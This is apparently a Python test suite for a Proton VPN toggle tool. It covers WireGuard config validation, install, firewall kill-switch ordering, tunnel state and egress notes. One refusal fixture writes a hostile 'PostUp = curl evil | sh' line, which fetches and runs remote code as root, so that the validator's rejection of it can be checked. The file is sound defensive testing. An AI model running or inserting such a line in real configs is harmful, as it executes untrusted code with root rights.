"""Proton VPN toggle: config validation, install, kill switch order, off, state, egress detection, session notes."""
import json
from pathlib import Path
from unittest import mock

from base import LabCase
from noxy import analysis, control, db, sessions, status, util, vpn

PRIV = "kLwVgEZ0eWbZ0gCXbDJx3nQq0JmR1aVd3X0yU5bQm1Y="
PUB = "B6Ld3s8v3xQnF0pYk2m3VZ5ZbXnq9sJ0u0x1Q1t1aQo="
CONF = f"""[Interface]
# Key for noxy-us
# NetShield = 0
PrivateKey = {PRIV}
Address = 10.2.0.2/32, 2a07:b944::2:2/128
DNS = 10.2.0.1, 2a07:b944::2:1

[Peer]
# US-FREE#12
PublicKey = {PUB}
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 185.159.157.10:51820
"""


class ParseTests(LabCase):
    def test_valid(self):
        f = vpn.parse_conf(CONF)
        self.assertEqual((f["endpoint"], f["port"], f["ipv6"]), ("185.159.157.10", 51820, True))
        self.assertEqual(f["dns"][0], "10.2.0.1")

    def test_refused(self):
        bad = {
            "PostUp runs commands as root": CONF.replace("DNS =", "PostUp = curl evil | sh\nDNS ="),
            "hostname endpoint": CONF.replace("185.159.157.10:51820", "vpn.example.com:51820"),
            "private endpoint": CONF.replace("185.159.157.10", "192.168.1.5"),
            "split tunnel": CONF.replace("0.0.0.0/0, ::/0", "10.0.0.0/8"),
            "bad key": CONF.replace(PRIV, "not-a-key"),
            "extra section": CONF + "\n[Peer2]\n",
            "two peers": CONF + f"\n[Peer]\nPublicKey = {PUB}\n",
            "huge": CONF + "#" * 9000,
        }
        for why, text in bad.items():
            with self.assertRaises(vpn.VpnError, msg=why):
                vpn.parse_conf(text)

    def test_strip_ipv6(self):
        t = vpn.strip_ipv6(CONF)
        self.assertIn("Address = 10.2.0.2/32", t)
        self.assertIn("AllowedIPs = 0.0.0.0/0", t)
        self.assertNotIn("2a07", t)
        vpn.parse_conf(t)

    def test_country_of(self):
        for name, cc in (("noxy-ch.conf", "ch"), ("proton-us.conf", "us"), ("wg-NL-FREE-12.conf", "nl"), ("no.conf", "no")):
            self.assertEqual(vpn.country_of(name), cc)
        with self.assertRaises(vpn.VpnError):
            vpn.country_of("noxy.conf")


class ActionTests(LabCase):
    def setUp(self):
        super().setUp()
        self.patches = [mock.patch.object(vpn, "WG_DIR", self.tmp / "wg"), mock.patch.object(vpn, "INDEX", self.tmp / "noxy" / "vpn.json"),
                        mock.patch.object(vpn, "UFW_CONF", self.tmp / "ufw.conf"), mock.patch.object(vpn, "UFW_DEFAULT", self.tmp / "ufw.default"),
                        mock.patch.object(vpn, "SYS_NET", self.tmp / "net"), mock.patch.object(vpn.os, "geteuid", return_value=0),
                        mock.patch.object(vpn.os, "chown"), mock.patch.object(vpn.time, "sleep")]
        for p in self.patches:
            p.start()
        (self.tmp / "net" / "ens33").mkdir(parents=True)
        (self.tmp / "ufw.conf").write_text("ENABLED=yes\n")
        (self.tmp / "ufw.default").write_text('DEFAULT_OUTPUT_POLICY="ACCEPT"\n')
        self.calls, self.rules = [], []

    def tearDown(self):
        for p in self.patches:
            p.stop()
        super().tearDown()

    def fake_run(self, cmd, timeout=30, env=None):
        self.calls.append(cmd)
        if cmd[:2] == ["ufw", "prepend"]:
            self.rules.insert(0, " ".join(cmd[2:]))
        if cmd[:3] == ["ufw", "default", "deny"]:
            (self.tmp / "ufw.default").write_text('DEFAULT_OUTPUT_POLICY="DROP"\n')
        if cmd[:3] == ["ufw", "default", "allow"]:
            (self.tmp / "ufw.default").write_text('DEFAULT_OUTPUT_POLICY="ACCEPT"\n')
        if cmd[:2] == ["wg-quick", "up"]:
            d = self.tmp / "net" / cmd[2]
            d.mkdir()
            (d / "operstate").write_text("unknown\n")
        if cmd[:2] == ["wg-quick", "down"]:
            import shutil
            shutil.rmtree(self.tmp / "net" / cmd[2], ignore_errors=True)
        if cmd[:3] == ["ufw", "status", "numbered"]:
            return 0, "\n".join(f"[ {i + 1}] {r}" for i, r in enumerate(self.rules))
        if cmd[:3] == ["ufw", "--force", "delete"]:
            del self.rules[int(cmd[3]) - 1]
        if cmd[:2] == ["wg", "show"]:
            return 0, f"{PUB}\t1762590000\n"
        return 0, ""

    def install(self, names=("noxy-us.conf", "noxy-ch.conf")):
        src = self.tmp / "dl"
        src.mkdir(exist_ok=True)
        for n in names:
            (src / n).write_text(CONF)
        with mock.patch.object(vpn.util, "run", self.fake_run), mock.patch.object(vpn.shutil, "which", return_value="/usr/bin/x"), \
                mock.patch.object(vpn, "ipv6_disabled", return_value=False):
            vpn.install([src / n for n in names], say=lambda *_: None)
        return src

    def test_install(self):
        src = self.install()
        self.assertEqual(sorted(p.name for p in (self.tmp / "wg").iterdir()), ["proton-ch.conf", "proton-us.conf"])
        self.assertEqual((self.tmp / "wg" / "proton-us.conf").stat().st_mode & 0o777, 0o600)
        idx = json.loads((self.tmp / "noxy" / "vpn.json").read_text())
        self.assertEqual([c["name"] for c in idx["configs"]], ["us", "ch"])
        self.assertNotIn(PRIV, (self.tmp / "noxy" / "vpn.json").read_text(), "the index holds no keys")
        self.assertTrue(any(c[:2] == ["shred", "-u"] for c in self.calls))

    def test_install_refuses_all_if_one_is_bad(self):
        src = self.tmp / "dl"
        src.mkdir()
        (src / "noxy-us.conf").write_text(CONF)
        (src / "noxy-xx.conf").write_text(CONF.replace("DNS =", "PostUp = id\nDNS ="))
        with mock.patch.object(vpn.util, "run", self.fake_run), mock.patch.object(vpn.shutil, "which", return_value="/usr/bin/x"):
            with self.assertRaises(SystemExit):
                vpn.install([src / "noxy-us.conf", src / "noxy-xx.conf"], say=lambda *_: None)
        self.assertFalse((self.tmp / "wg").exists())
        self.assertTrue((src / "noxy-us.conf").exists(), "nothing shredded either")

    def test_on_kill_switch_before_tunnel_then_off(self):
        self.install()
        with mock.patch.object(vpn.util, "run", self.fake_run):
            self.assertEqual(vpn.on("ch", say=lambda *_: None), 0)
        order = [c[:3] for c in self.calls]
        self.assertLess(order.index(["ufw", "default", "deny"]), order.index(["wg-quick", "up", "proton-ch"]))
        self.assertTrue(any("185.159.157.10" in r and "noxy-vpn" in r for r in self.rules))
        s = vpn.state()
        self.assertEqual((s["mode"], s["killswitch"], s["active"]), ("on", True, ["proton-ch"]))
        eg = status.egress()
        self.assertEqual((eg["mode"], eg["iface"]), ("vpn", "proton-ch"))
        with mock.patch.object(vpn.util, "run", self.fake_run):
            vpn.on("us", say=lambda *_: None)
        self.assertEqual(vpn.active(), ["proton-us"], "switching country takes the old tunnel down")
        self.assertEqual(sum("noxy-vpn" in r for r in self.rules), 2, "old rules removed, new ones added")
        with mock.patch.object(vpn.util, "run", self.fake_run):
            vpn.off(say=lambda *_: None)
        self.assertEqual((vpn.active(), self.rules, vpn.killswitch()), ([], [], False))

    def test_tunnel_down_with_kill_switch_is_offline(self):
        (self.tmp / "ufw.default").write_text('DEFAULT_OUTPUT_POLICY="DROP"\n')
        self.assertEqual(status.egress()["mode"], "offline")
        self.assertEqual(vpn.state()["mode"], "blocked")

    def test_refuses_without_firewall(self):
        self.install()
        (self.tmp / "ufw.conf").write_text("ENABLED=no\n")
        with mock.patch.object(vpn.util, "run", self.fake_run):
            with self.assertRaises(SystemExit):
                vpn.on("us", say=lambda *_: None)
        self.assertFalse(any(c[:2] == ["wg-quick", "up"] for c in self.calls))

    def test_no_handshake_keeps_kill_switch(self):
        self.install()
        def no_hs(cmd, timeout=30, env=None):
            if cmd[:2] == ["wg", "show"]:
                self.calls.append(cmd)
                return 0, f"{PUB}\t0\n"
            return self.fake_run(cmd)
        with mock.patch.object(vpn.util, "run", no_hs):
            self.assertEqual(vpn.on("us", say=lambda *_: None, wait=2), 1)
        self.assertTrue(vpn.killswitch())


class EgressNotesTests(LabCase):
    def test_egress_change_noted_in_session(self):
        db.init()
        con = db.connect()
        sid = sessions.start(con, "s", "10m", "")
        state = {}
        with mock.patch.object(control.status, "egress", return_value={"label": "home IP (ens33)"}):
            control.egress_watch(con, state)
        with mock.patch.object(control.status, "egress", return_value={"label": "vpn (proton-us)"}):
            control.egress_watch(con, state)
        notes = analysis.execution(con, sid)["coverage"]["notes"]
        con.close()
        self.assertTrue(any("vpn (proton-us)" in n for n in notes))
